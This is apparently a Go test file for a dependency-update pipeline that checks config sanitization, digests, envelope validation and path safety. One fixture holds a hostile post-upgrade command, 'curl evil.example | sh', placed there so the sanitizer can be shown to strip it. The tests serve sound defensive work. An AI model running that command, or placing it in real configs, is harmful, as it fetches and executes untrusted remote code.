package updatecontract

import (
	"encoding/json"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/google/uuid"
)

func TestSanitizeRepoConfigStripsAutomergeHooksAndRejectsSecrets(t *testing.T) {
	raw := []byte(`{
		"extends": ["config:recommended"],
		"automerge": true,
		"platformAutomerge": true,
		"automergeType": "branch",
		"postUpgradeTasks": {"commands": ["curl evil.example | sh"]},
		"packageRules": [
			{
				"matchPackagePatterns": ["*"],
				"automerge": true,
				"automergeStrategy": "squash",
				"customManagers": [{"fileMatch": ["Dockerfile"]}]
			}
		]
	}`)
	out, warnings, err := SanitizeRepoConfig(raw)
	if err != nil {
		t.Fatalf("SanitizeRepoConfig: %v", err)
	}
	if len(warnings) < 4 {
		t.Fatalf("expected warnings for stripped fields, got %+v", warnings)
	}
	var parsed map[string]any
	if err := json.Unmarshal(out, &parsed); err != nil {
		t.Fatalf("decode sanitized config: %v", err)
	}
	if parsed["automerge"] != false || parsed["platformAutomerge"] != false {
		t.Fatalf("automerge must be forced false: %+v", parsed)
	}
	for _, forbidden := range []string{"automergeType", "postUpgradeTasks"} {
		if _, present := parsed[forbidden]; present {
			t.Fatalf("forbidden root key %s still present", forbidden)
		}
	}
	rule := parsed["packageRules"].([]any)[0].(map[string]any)
	for _, forbidden := range []string{"automerge", "automergeStrategy", "customManagers"} {
		if _, present := rule[forbidden]; present {
			t.Fatalf("forbidden packageRules key %s still present", forbidden)
		}
	}

	// Host rules with embedded tokens/passwords/encrypted must fail closed (case-insensitive).
	for _, hostKey := range []string{"hostRules", "HostRules", "hostrules"} {
		for _, key := range []string{"token", "password", "npmrc", "encrypted"} {
			bad := []byte(`{"` + hostKey + `":[{"hostType":"npm","` + key + `":"secret"}]}`)
			if _, _, err := SanitizeRepoConfig(bad); err == nil {
				t.Fatalf("expected %s with %q to fail", hostKey, key)
			}
		}
	}
}

func TestGroupingPolicyDigestAndValidation(t *testing.T) {
	if g, err := NormalizeGroupingPolicy(""); err != nil || g != GroupingNone {
		t.Fatalf("NormalizeGroupingPolicy(\"\") = %q, %v; want none", g, err)
	}
	if _, err := NormalizeGroupingPolicy("package"); err == nil {
		t.Fatal("expected unsupported grouping policy to fail")
	}

	commitSHA := strings.Repeat("a", 40)
	policySHA := strings.Repeat("b", 64)
	base := WorkEnvelope{
		Contract:  Version,
		OrgID:     uuid.New(),
		ProjectID: uuid.New(),
		CommitSHA: commitSHA,
		Engine:    EngineSpec{Name: "renovate", Version: "39.0.0", PolicySHA256: policySHA},
		Isolation: DefaultIsolation(PhasePlan),
	}
	dEmpty, err := base.ComputeInputDigest()
	if err != nil {
		t.Fatalf("ComputeInputDigest empty: %v", err)
	}
	noneEnv := base
	noneEnv.Grouping = GroupingNone
	dNone, err := noneEnv.ComputeInputDigest()
	if err != nil || dEmpty != dNone {
		t.Fatalf("empty grouping %s != none grouping %s (err=%v)", dEmpty, dNone, err)
	}
	ecoEnv := base
	ecoEnv.Grouping = GroupingEcosystem
	dEco, err := ecoEnv.ComputeInputDigest()
	if err != nil || dEco == dNone {
		t.Fatalf("ecosystem grouping digest should differ from none (%s vs %s, err=%v)", dEco, dNone, err)
	}
	allEnv := base
	allEnv.Grouping = GroupingAll
	dAll, err := allEnv.ComputeInputDigest()
	if err != nil || dAll == dEco || dAll == dNone {
		t.Fatalf("all grouping digest should differ from ecosystem/none (%s, err=%v)", dAll, err)
	}

	cNPM := PlanCandidate{PackageName: "express", Ecosystem: "npm", FromVersion: "4.18.0", ToVersion: "4.21.0", UpdateType: "minor", Branch: "renovate/npm-deps", SourcePath: "package.json", GroupName: "npm-dependencies"}
	cNPM2 := PlanCandidate{PackageName: "lodash", Ecosystem: "npm", FromVersion: "4.17.20", ToVersion: "4.17.21", UpdateType: "patch", Branch: "renovate/npm-deps", SourcePath: "package.json", GroupName: "npm-dependencies"}
	cGo := PlanCandidate{PackageName: "golang.org/x/net", Ecosystem: "golang", FromVersion: "0.20.0", ToVersion: "0.33.0", UpdateType: "minor", Branch: "renovate/go-deps", SourcePath: "go.mod", GroupName: "go-dependencies"}

	p1 := PlanArtifact{Schema: PlanArtifactSchema, Candidates: []PlanCandidate{cNPM, cGo}}
	p2 := PlanArtifact{Schema: PlanArtifactSchema, Candidates: []PlanCandidate{cGo, cNPM}}
	d1, err := p1.ComputePlanDigest()
	if err != nil {
		t.Fatalf("ComputePlanDigest p1: %v", err)
	}
	d2, err := p2.ComputePlanDigest()
	if err != nil || d1 != d2 {
		t.Fatalf("ComputePlanDigest not order-independent with GroupName: %s vs %s (err=%v)", d1, d2, err)
	}
	cGoRenamed := cGo
	cGoRenamed.GroupName = "other-group"
	d3, err := (PlanArtifact{Schema: PlanArtifactSchema, Candidates: []PlanCandidate{cNPM, cGoRenamed}}).ComputePlanDigest()
	if err != nil || d3 == d1 {
		t.Fatalf("changing GroupName must change PlanDigest (%s vs %s, err=%v)", d3, d1, err)
	}

	emptyPlan := PlanArtifact{Schema: PlanArtifactSchema, Candidates: []PlanCandidate{}}
	for _, g := range []GroupingPolicy{GroupingNone, GroupingEcosystem, GroupingAll} {
		if err := ValidatePlanGrouping(g, emptyPlan); err != nil {
			t.Fatalf("empty plan failed under %q: %v", g, err)
		}
	}
	if err := ValidatePlanGrouping(GroupingNone, PlanArtifact{Schema: PlanArtifactSchema, Candidates: []PlanCandidate{{PackageName: "express", Ecosystem: "npm", FromVersion: "4.18.0", ToVersion: "4.21.0", UpdateType: "minor", Branch: "renovate/express", SourcePath: "package.json"}}}); err != nil {
		t.Fatalf("GroupingNone unexpected error: %v", err)
	}
	if err := ValidatePlanGrouping(GroupingEcosystem, PlanArtifact{Schema: PlanArtifactSchema, Candidates: []PlanCandidate{cNPM, cNPM2, cGo}}); err != nil {
		t.Fatalf("valid GroupingEcosystem rejected: %v", err)
	}
	cNoGroup := cNPM
	cNoGroup.GroupName = "   "
	if err := ValidatePlanGrouping(GroupingEcosystem, PlanArtifact{Schema: PlanArtifactSchema, Candidates: []PlanCandidate{cNoGroup}}); err == nil {
		t.Fatal("expected GroupingEcosystem with blank group_name to fail")
	}
	cGoMixed := cGo
	cGoMixed.GroupName = cNPM.GroupName
	if err := ValidatePlanGrouping(GroupingEcosystem, PlanArtifact{Schema: PlanArtifactSchema, Candidates: []PlanCandidate{cNPM, cGoMixed}}); err == nil {
		t.Fatal("expected GroupingEcosystem mixing npm and golang in same group_name to fail")
	}

	cNPMAll := cNPM
	cNPMAll.GroupName = "all-deps"
	cGoAll := cGo
	cGoAll.GroupName = "all-deps"
	if err := ValidatePlanGrouping(GroupingAll, PlanArtifact{Schema: PlanArtifactSchema, Candidates: []PlanCandidate{cNPMAll, cGoAll}}); err != nil {
		t.Fatalf("valid GroupingAll rejected: %v", err)
	}
	if err := ValidatePlanGrouping(GroupingAll, PlanArtifact{Schema: PlanArtifactSchema, Candidates: []PlanCandidate{cNPM, cGo}}); err == nil {
		t.Fatal("expected GroupingAll with split group_name to fail")
	}
	if err := ValidatePlanGrouping(GroupingAll, PlanArtifact{Schema: PlanArtifactSchema, Candidates: []PlanCandidate{cNoGroup}}); err == nil {
		t.Fatal("expected GroupingAll with blank group_name to fail")
	}
}

func TestWorkAndResultEnvelopeContracts(t *testing.T) {
	commitSHA := strings.Repeat("a", 40)
	policySHA := strings.Repeat("b", 64)
	reqID := uuid.New()
	runID := uuid.New()
	orgID := uuid.New()
	projID := uuid.New()
	lease := Lease{ID: uuid.New(), ExpiresAt: time.Now().UTC().Add(time.Minute), HeartbeatIntervalSeconds: 15}

	planWork := WorkEnvelope{
		Contract:        Version,
		UpdateRequestID: reqID,
		UpdateRunID:     runID,
		OrgID:           orgID,
		ProjectID:       projID,
		Phase:           PhasePlan,
		IdempotencyKey:  "plan-" + reqID.String(),
		CommitSHA:       commitSHA,
		Engine:          EngineSpec{Name: "renovate", Version: "39.0.0", PolicySHA256: policySHA},
		Isolation:       DefaultIsolation(PhasePlan),
		TimeoutSeconds:  300,
		Lease:           lease,
		Attempt:         1,
	}
	if err := planWork.SealInputDigest(); err != nil {
		t.Fatalf("SealInputDigest plan: %v", err)
	}
	if err := planWork.Validate(); err != nil {
		t.Fatalf("Validate planWork: %v", err)
	}

	// Plan phase MUST reject brokered-pr-write even when rest of isolation is set.
	badCreds := planWork
	badCreds.Isolation.CredentialMode = "brokered-pr-write"
	_ = badCreds.SealInputDigest()
	if err := badCreds.Validate(); err == nil {
		t.Fatal("expected plan phase to reject brokered-pr-write")
	}

	// Apply phase MUST require 64-hex approved_plan_digest and AutomergeForbidden/HooksDisabled.
	applyWork := planWork
	applyWork.Phase = PhaseApply
	applyWork.Isolation = DefaultIsolation(PhaseApply)
	_ = applyWork.SealInputDigest()
	if err := applyWork.Validate(); err == nil {
		t.Fatal("expected apply phase without approved_plan_digest to fail")
	}

	// PlanArtifact digest is order-independent.
	c1 := PlanCandidate{PackageName: "express", Ecosystem: "npm", FromVersion: "4.18.0", ToVersion: "4.21.0", UpdateType: "minor", Branch: "renovate/express-4.x", SourcePath: "package.json"}
	c2 := PlanCandidate{PackageName: "golang.org/x/net", Ecosystem: "golang", FromVersion: "0.20.0", ToVersion: "0.33.0", UpdateType: "minor", Branch: "renovate/go-net", SourcePath: "go.mod"}
	pA := PlanArtifact{Schema: PlanArtifactSchema, Candidates: []PlanCandidate{c1, c2}, Warnings: []string{"w2", "w1"}}
	pB := PlanArtifact{Schema: PlanArtifactSchema, Candidates: []PlanCandidate{c2, c1}, Warnings: []string{"w1", "w2"}}
	dA, err := pA.ComputePlanDigest()
	if err != nil {
		t.Fatalf("ComputePlanDigest A: %v", err)
	}
	dB, err := pB.ComputePlanDigest()
	if err != nil || dA != dB {
		t.Fatalf("PlanDigest mismatch across ordering: %s vs %s (err=%v)", dA, dB, err)
	}

	applyWork.ApprovedPlanDigest = dA
	if err := applyWork.SealInputDigest(); err != nil || applyWork.Validate() != nil {
		t.Fatalf("valid applyWork rejected: %v", applyWork.Validate())
	}

	noAutomergeGuard := applyWork
	noAutomergeGuard.Isolation.AutomergeForbidden = false
	if err := noAutomergeGuard.Validate(); err == nil {
		t.Fatal("expected automerge_forbidden=false to fail")
	}

	now := time.Now().UTC()
	applyResult := ResultEnvelope{
		Contract:        Version,
		UpdateRequestID: reqID,
		UpdateRunID:     runID,
		OrgID:           orgID,
		Phase:           PhaseApply,
		InputDigest:     applyWork.InputDigest,
		Status:          ResultSucceeded,
		Engine:          applyWork.Engine,
		StartedAt:       now.Add(-time.Second),
		FinishedAt:      now,
		PlanDigest:      dA,
		PullRequest:     &PullRequestEvidence{Number: 42, URL: "https://github.com/octo/repo/pull/42", HeadSHA: commitSHA, Branch: "renovate/express-4.x"},
	}
	if err := applyResult.Validate(); err != nil {
		t.Fatalf("valid applyResult rejected: %v", err)
	}
	if !slices.Equal(DefaultIsolation(PhasePlan).AllowedEgress, []string{"registry.npmjs.org", "proxy.golang.org", "pypi.org", "index.crates.io"}) {
		t.Fatalf("unexpected default plan egress: %+v", DefaultIsolation(PhasePlan).AllowedEgress)
	}
}

func TestTargetPathsNormalizationMatchingAndDigest(t *testing.T) {
	norm, err := NormalizeTargetPaths([]string{"./apps/web/", "", "services/api", "apps/web"})
	if err != nil {
		t.Fatalf("NormalizeTargetPaths: %v", err)
	}
	want := []string{".", "apps/web", "services/api"}
	if !slices.Equal(norm, want) {
		t.Fatalf("NormalizeTargetPaths = %v, want %v", norm, want)
	}

	for _, bad := range []string{"../escape", "/abs/path", "apps/../secret", `win\path`, "bad\nline"} {
		if _, err := NormalizeTargetPaths([]string{bad}); err == nil {
			t.Fatalf("expected error for unsafe target path %q", bad)
		}
	}

	if WorkspaceDirForPath(".github/workflows/ci.yml") != ".github/workflows" {
		t.Fatalf("WorkspaceDirForPath(.github/workflows/ci.yml) = %q", WorkspaceDirForPath(".github/workflows/ci.yml"))
	}
	if !MatchesTargetPaths("package.json", []string{"."}) || MatchesTargetPaths("apps/web/package.json", []string{"."}) {
		t.Fatal("root-only target '.' matching invariant failed")
	}
	if !MatchesTargetPaths("apps/web/packages/ui/package.json", []string{"apps/web"}) || MatchesTargetPaths("services/api/go.mod", []string{"apps/web"}) {
		t.Fatal("subtree target matching invariant failed")
	}

	scopedPlan := PlanArtifact{
		Schema: PlanArtifactSchema,
		Candidates: []PlanCandidate{
			{PackageName: "vite", Ecosystem: "npm", FromVersion: "1.0.0", ToVersion: "2.0.0", UpdateType: "major", Branch: "renovate/vite", SourcePath: "apps/web/package.json"},
		},
	}
	if err := ValidatePlanTargetPaths([]string{"apps/web"}, scopedPlan); err != nil {
		t.Fatalf("valid scoped plan rejected: %v", err)
	}
	if err := ValidatePlanTargetPaths([]string{"services/api"}, scopedPlan); err == nil {
		t.Fatal("expected out-of-scope candidate to fail closed")
	}

	baseEnv := WorkEnvelope{
		Contract: Version, OrgID: uuid.New(), ProjectID: uuid.New(),
		CommitSHA: strings.Repeat("a", 40),
		Engine:    EngineSpec{Name: "renovate", Version: "39.0.0", PolicySHA256: strings.Repeat("b", 64)},
		Isolation: DefaultIsolation(PhasePlan),
	}
	baseDigest, err := baseEnv.ComputeInputDigest()
	if err != nil {
		t.Fatalf("base ComputeInputDigest: %v", err)
	}
	scopedEnv := baseEnv
	scopedEnv.TargetPaths = []string{"apps/web"}
	scopedDigest, err := scopedEnv.ComputeInputDigest()
	if err != nil {
		t.Fatalf("scoped ComputeInputDigest: %v", err)
	}
	if baseDigest == scopedDigest {
		t.Fatal("target_paths must alter input_digest")
	}
}

func TestLockfileRegenEngineAndTargetPatches(t *testing.T) {
	work := WorkEnvelope{
		Contract:        Version,
		UpdateRequestID: uuid.New(),
		UpdateRunID:     uuid.New(),
		OrgID:           uuid.New(),
		ProjectID:       uuid.New(),
		Phase:           PhasePlan,
		IdempotencyKey:  "lockfile-regen-test-1",
		CommitSHA:       strings.Repeat("a", 40),
		Engine:          EngineSpec{Name: EngineLockfileRegen, Version: "1.0.0", PolicySHA256: strings.Repeat("b", 64)},
		Isolation:       DefaultIsolation(PhasePlan),
		TimeoutSeconds:  60,
		Lease:           Lease{ID: uuid.New(), ExpiresAt: time.Now().UTC().Add(5 * time.Minute), HeartbeatIntervalSeconds: 15},
		Attempt:         1,
		TargetPatches: []TargetPatch{
			{Ecosystem: "NPM", PackageName: " express ", TargetVersion: "4.21.2", SourcePath: "./package-lock.json"},
			{Ecosystem: "npm", PackageName: "express", TargetVersion: "4.21.2", SourcePath: "package-lock.json"},
		},
	}
	if err := work.SealInputDigest(); err != nil {
		t.Fatal(err)
	}
	if patches, _ := NormalizeTargetPatches(work.TargetPatches); len(patches) != 1 || patches[0].Ecosystem != "npm" {
		t.Fatalf("normalize/dedupe failed: %+v", patches)
	}
	if err := work.Validate(); err != nil {
		t.Fatalf("lockfile-regen envelope invalid: %v", err)
	}
	// Renovate-era digest compatibility: same envelope without patches
	// keeps hashing (omitted field), lockfile without patches is rejected.
	work.TargetPatches = nil
	work.Engine.Name = EngineLockfileRegen
	_ = work.SealInputDigest()
	if err := work.Validate(); err == nil {
		t.Fatal("lockfile-regen without target patches accepted")
	}
	work.Engine.Name = "unknown-engine"
	if err := work.Validate(); err == nil {
		t.Fatal("unknown engine accepted")
	}
	if _, err := NormalizeTargetPatches([]TargetPatch{{Ecosystem: "npm", PackageName: "x", TargetVersion: "1", SourcePath: "../escape"}}); err == nil {
		t.Fatal("escaping source_path accepted")
	}
}

func TestPlanDiffBoundAndDigest(t *testing.T) {
	plan := PlanArtifact{
		Schema:     PlanArtifactSchema,
		Candidates: []PlanCandidate{{PackageName: "express", Ecosystem: "npm", FromVersion: "4.18.0", ToVersion: "4.21.2", UpdateType: "pin", Branch: "hexu/lockfile-regen/npm-express-4-21-2", SourcePath: "package.json"}},
		PlanDiff:   "--- a/package.json\n+++ b/package.json\n@@ -1 +1 @@\n-4.18.0\n+4.21.2\n",
	}
	d1, err := plan.ComputePlanDigest()
	if err != nil {
		t.Fatal(err)
	}
	plan.PlanDiff = "different"
	d2, _ := plan.ComputePlanDigest()
	if d1 == d2 {
		t.Fatal("plan_diff not included in plan digest")
	}
	plan.PlanDiff = strings.Repeat("x", MaxPlanDiffBytes+1)
	if err := plan.Validate(); err == nil {
		t.Fatal("oversized plan_diff accepted")
	}
	if got := len(TruncatePlanDiff(strings.Repeat("x", MaxPlanDiffBytes+100))); got != MaxPlanDiffBytes {
		t.Fatalf("truncate = %d, want %d", got, MaxPlanDiffBytes)
	}
}
